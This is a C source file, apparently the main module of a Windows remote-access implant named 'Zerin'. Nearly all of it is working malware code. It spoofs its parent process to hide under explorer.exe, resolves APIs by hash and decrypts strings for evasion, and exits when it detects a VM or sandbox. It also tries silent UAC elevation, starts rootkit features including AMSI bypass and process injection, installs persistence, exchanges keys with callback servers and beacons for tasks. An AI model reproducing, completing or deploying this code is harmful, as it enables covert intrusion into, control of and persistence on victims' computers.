#include "zerin.h"
#include <stdio.h>
#include <string.h>
#include <tlhelp32.h>

/* ── PPID spoofing: re-spawn under explorer.exe if launched from a browser ── */

/* Manual PBI definition — avoids winternl.h portability issues across MinGW/MSVC */
typedef struct {
    PVOID     Reserved1;
    PVOID     PebBaseAddress;
    PVOID     Reserved2[2];
    ULONG_PTR UniqueProcessId;
    ULONG_PTR InheritedFromUniqueProcessId;
} PBI_T;

static DWORD get_parent_pid(void) {
    typedef LONG (NTAPI *pNtQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    pNtQIP NtQIP = RESOLVE_API(HASH_NTDLL, HASH_NtQueryInformationProcess, pNtQIP);
    if (!NtQIP) return 0;

    PBI_T pbi;
    ULONG len;
    if (NtQIP(GetCurrentProcess(), 0 /* ProcessBasicInformation */, &pbi, sizeof(pbi), &len) != 0)
        return 0;
    return (DWORD)pbi.InheritedFromUniqueProcessId;
}

static BOOL parent_is_browser(DWORD ppid) {
    HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, ppid);
    if (!hp) return FALSE;

    char name[MAX_PATH];
    DWORD sz = MAX_PATH;
    BOOL ok = QueryFullProcessImageNameA(hp, 0, name, &sz);
    CloseHandle(hp);
    if (!ok) return FALSE;

    /* extract the filename from the full path */
    const char *slash = strrchr(name, '\\');
    const char *exe = slash ? slash + 1 : name;

    const char *browsers[] = {
        "brave.exe", "chrome.exe", "msedge.exe",
        "firefox.exe", "opera.exe", "iexplore.exe", NULL
    };
    for (int i = 0; browsers[i]; i++)
        if (_stricmp(exe, browsers[i]) == 0) return TRUE;
    return FALSE;
}

static DWORD find_explorer_pid(void) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "explorer.exe") == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static void maybe_respawn_under_explorer(void) {
    DWORD ppid = get_parent_pid();
    if (ppid == 0 || !parent_is_browser(ppid))
        return;

    DWORD explorer_pid = find_explorer_pid();
    if (explorer_pid == 0) return;

    HANDLE h_explorer = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, explorer_pid);
    if (!h_explorer) return;

    /* Build attribute list for parent-process spoofing */
    SIZE_T attr_size = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attr_size);
    LPPROC_THREAD_ATTRIBUTE_LIST attrs = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(
        GetProcessHeap(), 0, attr_size);
    if (!attrs) { CloseHandle(h_explorer); return; }

    if (!InitializeProcThreadAttributeList(attrs, 1, 0, &attr_size)) {
        HeapFree(GetProcessHeap(), 0, attrs);
        CloseHandle(h_explorer);
        return;
    }

    if (!UpdateProcThreadAttribute(attrs, 0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            &h_explorer, sizeof(HANDLE), NULL, NULL)) {
        DeleteProcThreadAttributeList(attrs);
        HeapFree(GetProcessHeap(), 0, attrs);
        CloseHandle(h_explorer);
        return;
    }

    /* Get our own exe path */
    WCHAR exe_path[MAX_PATH];
    GetModuleFileNameW(NULL, exe_path, MAX_PATH);

    STARTUPINFOEXW si;
    ZeroMemory(&si, sizeof(si));
    si.StartupInfo.cb = sizeof(si);
    si.lpAttributeList = attrs;

    PROCESS_INFORMATION pi;
    ZeroMemory(&pi, sizeof(pi));

    BOOL created = CreateProcessW(exe_path, NULL, NULL, NULL, FALSE,
        CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT,
        NULL, NULL, &si.StartupInfo, &pi);

    DeleteProcThreadAttributeList(attrs);
    HeapFree(GetProcessHeap(), 0, attrs);
    CloseHandle(h_explorer);

    if (created) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        ExitProcess(0);
    }
    /* If CreateProcess failed, continue running under the browser — better than not running */
}

int zerin_init(zerin_agent_t *agent) {
    memset(agent, 0, sizeof(*agent));

    // Initialize config from embedded defaults
    if (config_init(&agent->config) != 0)
        return ZERIN_ERR_CONFIG;

    // Set initial working directory
    if (GetCurrentDirectoryA(MAX_PATH, agent->cwd) == 0) {
        strncpy(agent->cwd, "C:\\", MAX_PATH - 1);
        agent->cwd[MAX_PATH - 1] = '\0';
    }

    agent->session_established = false;
    agent->sequence_number = 0;
    agent->running = true;

    return ZERIN_OK;
}

void zerin_cleanup(zerin_agent_t *agent) {
    // Zeroize all sensitive data
    secure_zero(agent->session_key, ZERIN_KEY_SIZE);
    secure_zero(agent->config.agent_privkey, 32);
    secure_zero(agent->config.server_pubkey, 32);
    secure_zero(agent, sizeof(*agent));
}

/* ── Release diagnostic file handle (temporary, used by config.c too) ── */
#ifdef DIAG_RELEASE
HANDLE g_rdiag = INVALID_HANDLE_VALUE;
#define RDIAG(msg) do { if (g_rdiag != INVALID_HANDLE_VALUE) { \
    DWORD _w; WriteFile(g_rdiag, msg, lstrlenA(msg), &_w, NULL); \
    FlushFileBuffers(g_rdiag); } } while(0)
#else
#define RDIAG(msg) ((void)0)
#endif

#ifdef _DEBUG

/* Win32 debug logger — bypasses CRT stdio entirely so it works
   even when the PE is manually loaded by the crypter stub. */
static HANDLE g_dbg_file = INVALID_HANDLE_VALUE;
static void dbg_init(void) {
    char path[MAX_PATH];
    DWORD len = GetEnvironmentVariableA("USERPROFILE", path, MAX_PATH);
    if (len > 0 && len < MAX_PATH - 30)
        lstrcatA(path, "\\Desktop\\zerin_debug.log");
    else
        lstrcpyA(path, "zerin_debug.log");
    g_dbg_file = CreateFileA(path, GENERIC_WRITE, FILE_SHARE_READ,
        NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
}
static void dbg_log(const char *msg) {
    if (g_dbg_file == INVALID_HANDLE_VALUE) return;
    DWORD written;
    WriteFile(g_dbg_file, msg, lstrlenA(msg), &written, NULL);
    FlushFileBuffers(g_dbg_file);
}

int main(void) {
    maybe_respawn_under_explorer();

    dbg_init();
    dbg_log("=== Zerin agent main() reached ===\r\n");

    /* Also try to set up CRT stdio for existing printf calls */
    AllocConsole();
    freopen("CONOUT$", "w", stdout);
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[DEBUG] Zerin agent starting...\n");
#else
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
                   LPSTR lpCmdLine, int nCmdShow) {
    (void)hInstance; (void)hPrevInstance;
    (void)lpCmdLine; (void)nCmdShow;

    maybe_respawn_under_explorer();
#endif

/* ── Release diagnostic logging (temporary) ────────────────────── */
#ifdef DIAG_RELEASE
    {
        char rpath[MAX_PATH];
        DWORD rlen = GetEnvironmentVariableA("TEMP", rpath, MAX_PATH);
        if (rlen > 0 && rlen < MAX_PATH - 30)
            lstrcatA(rpath, "\\zerin_release.log");
        else
            lstrcpyA(rpath, "zerin_release.log");
        g_rdiag = CreateFileA(rpath, GENERIC_WRITE, FILE_SHARE_READ,
            NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    }
    RDIAG("RELEASE: WinMain entered\r\n");
#endif

    zerin_agent_t agent;

    // Initialize agent
    RDIAG("RELEASE: calling zerin_init...\r\n");
    if (zerin_init(&agent) != ZERIN_OK) {
        RDIAG("RELEASE: zerin_init FAILED (config_validate rejected)\r\n");
        return 1;
    }
    RDIAG("RELEASE: zerin_init OK\r\n");

    // Derive a per-machine unique agent ID so the same payload binary
    // deployed to multiple machines produces unique IDs on the server.
    config_derive_machine_id(&agent.config);
    RDIAG("RELEASE: machine ID derived\r\n");

    // Initialize evasion subsystems (API resolution, string decryption, etc.)
    if (evasion_init() != 0) {
#ifdef _DEBUG
        printf("[DEBUG] evasion_init failed, continuing without evasion\n");
#endif
        RDIAG("RELEASE: evasion_init failed (continuing)\r\n");
    } else {
        RDIAG("RELEASE: evasion_init OK\r\n");
    }

#ifndef _DEBUG
    // Anti-VM / sandbox detection — silently exit if analysis environment detected
    if (evasion_check_vm()) {
        RDIAG("RELEASE: VM/sandbox detected, exiting\r\n");
        zerin_cleanup(&agent);
        return 0;
    }
    RDIAG("RELEASE: VM check passed\r\n");
#endif

#ifndef _DEBUG
    // Signal to the parent (non-elevated) process that we're alive.
    // This must happen BEFORE maybe_auto_elevate so the parent can verify.
    {
        extern void signal_elevated_running(void);
        signal_elevated_running();
    }
#endif

    // Try silent UAC elevation if not already admin (and enabled in config)
    if (agent.config.auto_elevate && !is_elevated()) {
        RDIAG("RELEASE: not elevated, trying auto-elevate\r\n");
        maybe_auto_elevate();
        RDIAG("RELEASE: auto-elevate returned (bypasses failed, continuing as non-admin)\r\n");
    } else {
        RDIAG("RELEASE: already elevated or auto-elevate disabled\r\n");
    }

    // Initialize rootkit subsystems (unhook, AMSI, injection)
    // rootkit_init checks cfg->rootkit_enabled internally
#ifdef _WIN32
    rootkit_init(&agent.config);
    RDIAG("RELEASE: rootkit_init done\r\n");
#endif

    // Check kill date before doing anything
    if (config_is_expired(&agent.config)) {
        RDIAG("RELEASE: kill date expired, exiting\r\n");
        zerin_cleanup(&agent);
        return 0;
    }
    RDIAG("RELEASE: kill date OK\r\n");

#ifdef _DEBUG
    // Debug mode: plaintext JSON beacons (no crypto required)
    printf("[DEBUG] Zerin agent starting in DEBUG mode (ID: %s)\n", agent.config.agent_id);

    // Quick 5-second sleep interval for testing
    agent.config.sleep_interval = 5;

    // Checkin with retry
    {
        int ok = 0;
        for (int i = 0; i < 5 && agent.running; i++) {
            if (debug_checkin(&agent) == 0) { ok = 1; break; }
            printf("[DEBUG] Retrying checkin in 3s...\n");
            Sleep(3000);
        }
        if (!ok) {
            printf("[DEBUG] Could not check in, exiting.\n");
            zerin_cleanup(&agent);
            return 1;
        }
    }

    // Auto-install persistence if configured
    persist_auto_install(&agent.config);

    // Start rootkit injection now that we have a session
    // (deferred from rootkit_init to ensure comms work first)
#ifdef _WIN32
    rootkit_start_injection();
#endif

    debug_beacon_loop(&agent);
#else
    // Production mode: encrypted binary protocol
    // Perform key exchange with retry
    RDIAG("RELEASE: starting key exchange\r\n");
    int retry_delay_ms = 5000;
    int exchanged = 0;

    while (!exchanged && agent.running) {
#ifdef DIAG_RELEASE
        {
            char abuf[128];
            wsprintfA(abuf, "RELEASE: kx attempt, url=%s\r\n",
                      agent.config.callback_urls[0]);
            RDIAG(abuf);
        }
#endif
        if (zerin_key_exchange(&agent) == ZERIN_OK) {
            exchanged = 1;
            RDIAG("RELEASE: key exchange SUCCESS\r\n");
            break;
        }
        RDIAG("RELEASE: kx attempt failed, backing off\r\n");
        platform_sleep_ms(retry_delay_ms);
        retry_delay_ms *= 2;
        if (retry_delay_ms > 300000) retry_delay_ms = 300000;  /* cap at 5 min */
    }

    if (!exchanged) {
        zerin_cleanup(&agent);
        return 1;
    }

    // Auto-install persistence if configured
    persist_auto_install(&agent.config);

    // Start rootkit injection now that we have a session
    // (deferred from rootkit_init to ensure comms work first)
#ifdef _WIN32
    rootkit_start_injection();
#endif

    // Enter main beacon loop
    zerin_beacon_loop(&agent);
#endif

    // Cleanup
#ifdef _WIN32
    rootkit_cleanup();
#endif
    evasion_cleanup();
    zerin_cleanup(&agent);
    return 0;
}
